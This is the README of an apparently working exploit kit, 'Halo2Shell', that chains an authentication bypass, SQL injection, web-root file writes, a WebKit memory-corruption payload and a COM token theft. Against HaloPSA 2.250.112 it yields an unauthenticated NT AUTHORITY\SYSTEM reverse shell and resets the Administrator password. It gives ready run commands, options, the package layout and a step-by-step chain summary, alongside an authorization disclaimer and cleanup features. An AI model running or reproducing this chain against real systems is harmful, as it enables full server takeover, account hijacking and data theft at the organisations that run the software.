# Halo2Shell

Unauthenticated remote-code-execution chain for HaloPSA **2.250.112 / database 2250** that ends in an `NT AUTHORITY\SYSTEM` shell and resets the linked Administrator password.

**Use only against systems you own or have explicit authorization to test.**

## Quick start

Requirements on the attacker host:

- Python 3.10+ with `requests`
- Bash
- Direct network access to the authorized HaloPSA target
- A free callback port reachable from the target (default `4444`)
- Mono `mcs` only if you rebuild the C# helper; a prebuilt helper is included

Connections are direct: inherited proxy environment variables are ignored. TLS certificate verification is disabled in this packaged copy (`verify=False`), so no CA certificate is required. Redirects remain disabled.

```sh
cd /tmp/Halo2Shell
./poc.sh --target https://10.30.1.202
```

The default action is a live run. There is no `--execute` flag. The runner:

1. verifies the target reports HaloPSA 2.250.112 / database 2250,
2. selects the local callback address and checks that the listener port is free,
3. runs the full chain,
4. prints the temporary Administrator API key and app ID,
5. resets the linked Administrator password, prints the login credentials, and verifies a real login with them,
6. retains the temporary API application for 30 minutes, and
7. removes all staged files, database fixtures, and control changes before exiting.

Typical output:

```text
HALOPSA_TEMP_ADMIN_API_KEY=<ephemeral key>
HALOPSA_TEMP_ADMIN_APP_ID=<uuid>
HALOPSA_ADMIN_USERNAME=<account username>
HALOPSA_ADMIN_EMAIL=<account email>
HALOPSA_ADMIN_PASSWORD=<generated password>
HALOPSA_ADMIN_AGENT_ID=<agent id>
{"admin_password_reset": true, "app_id": "...", "checks": {...}, "passed": true, ...}
```

The Administrator password is generated locally with upper-case, lower-case, digit and symbol characters and is never written to evidence. The runner verifies it through the target's `/auth/Account/Login` form with redirects disabled. Per-run evidence is written under `evidence/runs/` with mode `0600`.

## Interactive shell

```sh
cd /tmp/Halo2Shell
./poc.sh --target https://10.30.1.202 --interactive
```

This starts `interactive_listener.py` automatically. Once the SYSTEM shell connects, the runner verifies `whoami`, `whoami /groups`, and `hostname`, then leaves the PowerShell command loop attached to your terminal.

The Administrator username, email and newly generated password are printed before the `PS>`
prompt appears. You will then see a single `PS>` prompt per command. Enter one PowerShell command per line and press Enter. Type `exit` (or press Ctrl-D) to close the shell; the script then finishes cleanup and prints the final result. The default interactive timeout is 1800 seconds and can be changed with `--listener-timeout`.

The normal non-interactive proof mode remains available with `./poc.sh --target https://10.30.1.202`.

## Modes

```sh
# Read-only build and connectivity check (one HTTP GET)
./poc.sh --target https://10.30.1.202 --check

# Print the plan without target requests
./poc.sh --target https://10.30.1.202 --dry-run

# Self-cleaning API key run
./poc.sh --target https://10.30.1.202 --no-print-admin-key --no-retain-admin-key

# Leave the Administrator password unchanged
./poc.sh --target https://10.30.1.202 --no-reset-admin-password

# Revoke a retained key later
./poc.sh --target https://10.30.1.202 --revoke-app-id <UUID>
```

Useful options:

| Option | Purpose |
|---|---|
| `--target URL` | HTTPS target origin. |
| `--check` | Local checks plus one anonymous `GET /api/InstanceInfo`. |
| `--dry-run` | Zero target requests. |
| `--callback-host HOST` | Callback address; default `auto`. |
| `--tcp-port PORT` | Callback port; default `4444`. |
| `--interactive` | Keep the SYSTEM shell open at a `PS>` prompt for commands. |
| `--listener-timeout N` | Shell/interactive-session timeout; default `150` (`1800` with `--interactive`). |
| `--admin-agent-id N` | AgentID linked to the temporary API app and targeted for the password reset; default `3`. |
| `--web-root PATH` | HaloPSA API web root; default `C:\Halo\WebApp\api`. |
| `--static-prefix PREFIX` | Attachment URL prefix; default `/api/Attachments/SentItems/`. |
| `--print-admin-key` / `--no-print-admin-key` | Print the temporary API key or suppress it. |
| `--retain-admin-key` / `--no-retain-admin-key` | Retain or revoke the temporary API app. |
| `--key-ttl-minutes N` | Retained key lifetime from 1 to 240 minutes; default `30`. |
| `--key-file PATH` | Also write the key to a new mode-0600 file. |
| `--reset-admin-password` / `--no-reset-admin-password` | Reset the linked Administrator password and print credentials; default for live runs is on. |
| `--revoke-app-id UUID` | Remove one retained temporary API application. |
| `--evidence PATH` | Override the per-run evidence path. |
| `--verbose` | Print stage progress to stderr. |

Run `./poc.sh --help` for the complete flag list.

## Package layout

```text
poc.sh                         Entry point
reproduce.py                   Exploit runner and fixture management
reverse_listener.py            One-shot automated proof listener
interactive_listener.py        Interactive SYSTEM shell listener
build.sh                       Helper compiler driver
build_final_exploit.py         wkhtmltoimage payload builder
build_command_exploit.py       Command-line payload wrapper
exploit_final_template.js      WebKit 534 UAF/heap/ROP payload
bin/ObjrefSystemHelper.exe     Compiled COM SYSTEM-elevation helper
src/ObjrefSystemHelper.cs      Helper source
README.md                      This file
Blog-post.md                   Full write-up of the exploit chain
```

## Build

Only the helper needs compilation:

```sh
./build.sh
```

That runs:

```sh
mcs -platform:x64 -unsafe -optimize+ \
  -out:bin/ObjrefSystemHelper.exe src/ObjrefSystemHelper.cs
```

The runner automatically builds the helper if it is missing, and `--rebuild-helper` forces a rebuild. The JavaScript payload and listener are generated at runtime; no other build step is needed.

## Chain summary

1. Anonymous `POST /api/Tickets` with `_isimport=true` and `_importtype=slack` bypasses the anonymous-ticket gate and marks the request trusted.
2. A nested asset field with `_donotvalidate` and a caller-controlled `sqllookup` executes SQL as the HaloPSA database login.
3. The SQL creates a temporary all-scope Administrator API application; its generated key is used for the rest of the chain.
4. The API key writes a child `web.config`, helper, PowerShell runner and exploit JavaScript through EmailStore storage under the IIS web root.
5. A disposable EmailTemplate (`$WORKFLOWPROGRESS`) and Workflow stage load the script in `CoreHtmlToImage` -> bundled `wkhtmltoimage.exe` 0.12.5 / WebKit 534.34. The WebKit payload uses heap grooming, an ASLR-safe leak, arbitrary read/write and Win64 ROP to call `CreateProcessW` as the app pool.
6. The helper uses `SeImpersonatePrivilege` and `McpManagementService` COM `objref-in-Stat` to capture a SYSTEM token and launch the one-shot callback shell.
7. With the temporary Administrator API key, the runner changes the linked Administrator agent's password through `POST /api/Agent` (requires `CONTROL2.rallowpasswordoverride=1`), prints the username, email and new password, and verifies the new credential through the HaloPSA login form.

A fresh end-to-end validation returned a nonce-bound `nt authority\system` shell from `10.30.1.202`, reset the Administrator password, and verified the new credential.

## Target prerequisites

- HaloPSA 2.250.112 / database 2250.
- Bundled `CoreHtmlToImage` 1.0.6 and `wkhtmltoimage.exe` 0.12.5 / WebKit 534.34.
- Default Slack-import trust behavior and a reachable asset-field SQL lookup.
- Application database login with rights to insert the temporary Administrator API application (`db_owner` equivalent observed).
- Filesystem-backed EmailStore writes to `Attachments\SentItems` under a writable IIS web root.
- App-pool token with `SeImpersonatePrivilege` and permissive local `McpManagementService` COM activation.
- A callback address reachable from the target.

## Limitations

- Payload offsets and the workflow HTML layout are specific to the listed HaloPSA and `wkhtmltoimage` builds.
- The host privilege and COM prerequisites are environment-specific; removing them blocks the SYSTEM transition.
- The build gate refuses unknown app/database versions unless `--allow-unverified-build` is supplied.
- The default run changes the linked Administrator password and retains a time-bounded Administrator API key. Use `--no-reset-admin-password` if the password must remain unchanged, and revoke the temporary key with `--revoke-app-id` when finished.
- If a pre-trigger error leaves staged files, the evidence records `manual_cleanup_required` paths instead of claiming success.
- The script prints the new Administrator password to stdout; capture it securely. It does not write the password into evidence.
- No persistence, credential harvesting or lateral movement is performed by the bundled proof.
